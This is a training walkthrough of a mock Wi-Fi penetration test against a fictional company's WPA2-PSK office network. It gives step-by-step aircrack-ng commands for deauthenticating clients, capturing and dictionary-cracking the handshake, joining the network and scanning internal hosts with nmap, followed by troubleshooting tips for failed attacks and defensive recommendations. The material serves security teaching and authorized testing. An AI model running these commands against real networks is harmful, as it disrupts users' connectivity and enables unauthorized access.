# Real-Life Wi-Fi Penetration Testing Scenario

This end-to-end walkthrough closes out the [Enterprise Wireless Security & Reporting](Readme.md) module by chaining reconnaissance, handshake capture, cracking, and internal enumeration into one mock engagement against a WPA2-PSK office network.

> **Warning:** This scenario captures a WPA2 handshake, cracks a live pre-shared key, and deauthenticates clients — actions that disrupt connectivity and expose credentials. Run it only against networks you are explicitly authorized in writing to test.

## Scenario Overview

- A company named **Armour Infosec** requests a wireless security assessment of its office network.

### Objective

- Assess the security of the organization’s Wi-Fi infrastructure and identify weaknesses that could allow unauthorized access.

### Scope

| Item | Details |
|---|---|
| Target SSID | `ARMOUR-CORP` |
| Guest SSID | `ARMOUR-GUEST` |
| Security Type | WPA2-PSK |
| Environment | Office Building |
| Allowed Testing | Authorized Wi-Fi assessment only |
| Test Type | External / Unauthenticated |

---

## Phase 1 — Reconnaissance

### Identify Wireless Interfaces

```bash
iwconfig
```

> Example:

```bash
wlan0
wlan1
```

---

### Enable Monitor Mode

```bash
airmon-ng start wlan0
```

> Creates:

```bash
wlan0mon
```

---

### Discover Nearby Networks

```bash
airodump-ng wlan0mon
```

- Information gathered:

|Field|Description|
|---|---|
|BSSID|Router MAC Address|
|CH|Channel|
|ENC|Encryption Type|
|ESSID|Wi-Fi Name|
|PWR|Signal Strength|

- Example Target:

```text
BSSID              CH   ENC   ESSID
00:11:22:33:44:55  6    WPA2  ARMOUR-CORP
```

---

## Phase 2 — Target Isolation

### Focus on Specific Access Point

```bash
airodump-ng -c 6 --bssid 00:11:22:33:44:55 -w capture wlan0mon
```

- Purpose:

	- Capture WPA/WPA2 handshake

	- Monitor connected clients

	- Save packets to file


> Generated Files:

```text
capture.cap
capture.csv
capture.kismet.csv
```

---

## Phase 3 — Client Discovery

- Observe connected stations:

```text
STATION              BSSID
AA:BB:CC:DD:EE:FF    00:11:22:33:44:55
```

> A connected client is required for handshake capture.

---

## Phase 4 — Handshake Capture

### Deauthentication Attack

```bash
aireplay-ng --deauth 10 -a 00:11:22:33:44:55 wlan0mon
```

- Or target a specific client:

```bash
aireplay-ng --deauth 10 -a 00:11:22:33:44:55 -c AA:BB:CC:DD:EE:FF wlan0mon
```

- Purpose:

	- Force client reconnection

	- Capture WPA handshake


---

### Verify Handshake

- Top-right corner in `airodump-ng`:

```text
WPA Handshake: 00:11:22:33:44:55
```

---

## Phase 5 — Password Cracking

- Dictionary Attack

```bash
aircrack-ng capture.cap -w rockyou.txt
```

> Example Result:

```text
KEY FOUND! [ Summer@2025 ]
```

---

## Phase 6 — Network Access

### Connect to Target Network

```bash
nmcli dev wifi connect "ARMOUR-CORP" password "Summer@2025"
```

---

## Phase 7 — Internal Enumeration

### Discover Hosts

```bash
nmap -sn 192.168.1.0/24
```


### Service Enumeration

```bash
nmap -sV 192.168.1.10
```

Example Findings:

|Service|Port|
|---|---|
|SMB|445|
|RDP|3389|
|HTTP|80|
|HTTPS|443|

---

## Phase 8 — Common Findings

### Weak WPA2 Password

> Example:

```text
Company@123
Welcome123
Summer2025
```


### WPS Enabled

- Check:

```bash
wash -i wlan0mon
```

- Possible Risk:

	- PIN brute-force attacks

	- Unauthorized access



### Client Isolation Disabled

- Attackers may communicate directly with connected clients.


### Rogue Access Point Susceptibility

- Users may connect to fake APs broadcasting:

```text
ARMOUR-CORP
```

---

## Phase 9 — Reporting

### Example Findings Table

|Severity|Finding|
|---|---|
|High|Weak WPA2 Pre-Shared Key|
|High|WPS Enabled|
|Medium|Guest Network Can Reach Internal LAN|
|Medium|Legacy WPA Supported|
|Low|AP Management Interface Exposed|

---

## Recommendations

### Use Strong Passwords

Example:

```text
N7$vQ!2zL@9#Pw
```


### Disable WPS

WPS should be disabled on all corporate APs.


### Enable WPA3

Prefer:

```text
WPA3-Personal
```

or

```text
WPA3-Enterprise
```

---

## Separate Guest Network

- Implement:

	- VLAN segmentation

	- ACL restrictions

	- Client isolation


---

## Monitor Rogue APs

- Deploy:

	- Wireless IDS/IPS

	- Rogue AP detection

	- Continuous monitoring


---

## Typical Tools Used

|Tool|Purpose|
|---|---|
|aircrack-ng|Wi-Fi attacks|
|airodump-ng|Packet capture|
|aireplay-ng|Deauthentication|
|reaver|WPS attacks|
|wash|WPS discovery|
|hcxdumptool|PMKID capture|
|hashcat|GPU password cracking|
|Wireshark|Packet analysis|
|hostapd-wpe|Evil Twin attacks|

---

## Important Notes

- Perform Wi-Fi testing only with written authorization.

- Deauthentication attacks may disrupt business operations.

- WPA3 networks may resist traditional attacks.

- Modern routers can detect excessive deauthentication traffic.

- Many Wi-Fi 6 routers implement Protected Management Frames (PMF), reducing attack effectiveness.

---

## Troubleshooting

| Symptom | Cause / Fix |
|---|---|
| `airmon-ng start wlan0` reports processes that may cause trouble | Kill interfering services first: `airmon-ng check kill` (stops NetworkManager/wpa_supplicant). |
| No `WPA Handshake` appears in `airodump-ng` top-right | No client is associated, or you are on the wrong channel — lock to the AP channel with `-c` and wait for a client to reconnect after the deauth. |
| Deauthentication has no effect | The AP enforces Protected Management Frames (PMF/802.11w) — common on WPA3 and Wi-Fi 6 routers. Try a PMKID capture with `hcxdumptool` instead. |
| `aircrack-ng` finishes with "Passphrase not in dictionary" | The PSK is not in the wordlist; use a larger or targeted list (e.g. rule-mangled `rockyou.txt`) or pivot to GPU cracking with `hashcat`. |
| Handshake capture is incomplete / not crackable | Only a partial 4-way handshake was recorded — re-capture all four EAPOL frames, or confirm the `.cap` with `aircrack-ng capture.cap` before cracking. |
| `nmcli` connect fails after cracking the key | Wrong SSID/band or MAC filtering is enabled — verify the ESSID, try the correct 2.4/5 GHz radio, and check for allow-lists. |

## Related
- [Wireless-Penetration-Testing](../Introduction-to-Wireless-Networks/Wireless-Penetration-Testing.md) — parent MOC that frames this scenario in a full wireless methodology
- [Aircrack-ng](../WEP-Cracking-Techniques/Aircrack-ng.md) — primary suite used throughout (airmon-ng, airodump-ng, aireplay-ng, aircrack-ng)
- [WPA-and-WPA2-Cracking](../WPA-WPA2-Cracking/WPA-and-WPA2-Cracking.md) — the target SSID uses WPA2-PSK; that note covers the cracking technique in depth
- [Deauthentication-Attacks](../Wireless-Denial-of-Service-Attacks/Deauthentication-Attacks.md) — Phase 3 forces a handshake using aireplay-ng -0
- [Wifiphisher](../Wireless-MITM-and-Rogue-Access-Points/Wifiphisher.md) — evil-twin / rogue-AP technique referenced in the scenario's extended tool table
- [WiFi-Encryption-Protocols](../Wireless-Encryption-and-Authentication/WiFi-Encryption-Protocols.md) — background reference for WPA2-PSK and encryption context
